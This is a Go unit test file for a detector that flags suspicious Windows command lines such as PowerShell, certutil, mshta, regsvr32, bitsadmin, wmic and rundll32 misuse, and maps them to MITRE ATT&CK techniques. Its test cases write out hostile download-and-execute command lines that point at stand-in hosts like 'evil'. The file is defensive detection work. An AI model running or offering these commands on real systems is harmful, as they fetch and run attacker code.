package process

import (
	"strings"
	"testing"

	"github.com/rayk0l/corvus/internal/core"
)

func TestBinKey(t *testing.T) {
	cases := map[string]string{
		"POWERSHELL.EXE": "powershell",
		"cmd.exe":        "cmd",
		" Wmic ":         "wmic",
		"chrome.exe":     "chrome",
	}
	for in, want := range cases {
		if got := binKey(in); got != want {
			t.Errorf("binKey(%q) = %q, want %q", in, got, want)
		}
	}
}

// Golden cases mirroring legacy-python/tests/test_process_cmdline.py intent.
func TestAnalyseCmdlineLOLBins(t *testing.T) {
	cases := []struct {
		bin      string
		cmdline  string
		exePath  string
		wantRisk core.RiskLevel
		wantMit  string
	}{
		{"powershell.exe", `powershell -enc SGVsbG8gd29ybGQ=`, "", core.RiskHigh, "T1059.001"},
		{"powershell.exe", `powershell -nop -w hidden -c IEX(New-Object Net.WebClient).downloadstring('http://x')`, "", core.RiskHigh, "T1059.001"},
		{"certutil.exe", `certutil -urlcache -f http://evil/x.exe x.exe`, "", core.RiskHigh, "T1105"},
		{"certutil.exe", `certutil -decode payload.b64 out.bin`, "", core.RiskHigh, "T1140"},
		{"mshta.exe", `mshta javascript:alert(1)`, "", core.RiskHigh, "T1218.005"},
		{"mshta.exe", `mshta http://evil.tld/a.hta`, "", core.RiskHigh, "T1218.005"},
		{"regsvr32.exe", `regsvr32 /s /n /u /i:http://evil/x.sct scrobj.dll`, "", core.RiskHigh, "T1218.010"},
		{"bitsadmin.exe", `bitsadmin /transfer job http://evil/x.exe C:\Temp\x.exe`, "", core.RiskHigh, "T1197"},
		{"wmic.exe", `wmic process call create "cmd /c evil.exe"`, "", core.RiskHigh, "T1047"},
		{"rundll32.exe", `rundll32 javascript:\..\..\mshtml,RunHTMLApplication`, "", core.RiskHigh, "T1218.011"},
		{"cmd.exe", `cmd.exe /c powershell -enc AAAA`, "", core.RiskHigh, "T1059.003"},
	}
	for _, tc := range cases {
		got := analyseCmdline(tc.bin, tc.cmdline, tc.exePath)
		if len(got) == 0 {
			t.Errorf("%s: expected findings for %q, got none", tc.bin, tc.cmdline)
			continue
		}
		found := false
		for _, f := range got {
			if f.MitreID == tc.wantMit {
				found = true
				if f.Risk != tc.wantRisk {
					t.Errorf("%s: risk=%v want=%v (%s)", tc.bin, f.Risk, tc.wantRisk, f.Title)
				}
				break
			}
		}
		if !found {
			t.Errorf("%s: no finding with MITRE %s (got %d findings)", tc.bin, tc.wantMit, len(got))
		}
	}
}

func TestAnalyseCmdlineBenign(t *testing.T) {
	benign := [][]string{
		{"notepad.exe", `"C:\Windows\notepad.exe"`},
		{"powershell.exe", `powershell Get-Process`},
		{"cmd.exe", `cmd /c dir`},
		{"certutil.exe", `certutil -hashfile file.exe SHA256`},
	}
	for _, c := range benign {
		if got := analyseCmdline(c[0], c[1], ""); len(got) > 0 {
			t.Errorf("benign flagged: %s %s -> %v", c[0], c[1], got[0].Title)
		}
	}
}

func TestGeneralPatternsUserlandOnly(t *testing.T) {
	// URL in cmdline only flags when exe lives in a user-writable path.
	got := analyseCmdline("myapp.exe", `myapp --feed http://example.com/rss`,
		`C:\Program Files\MyApp\myapp.exe`)
	if len(got) != 0 {
		t.Errorf("signed-path app should not flag on URL; got %v", got[0].Title)
	}

	got2 := analyseCmdline("myapp.exe", `myapp --feed http://example.com/rss`,
		`C:\Users\bob\AppData\Local\Temp\myapp.exe`)
	if len(got2) == 0 {
		t.Error("userland app with URL in cmdline should flag")
	}
	if !strings.Contains(got2[0].Details["pattern"].(string), "URL") {
		t.Errorf("unexpected pattern: %v", got2[0].Details["pattern"])
	}
}
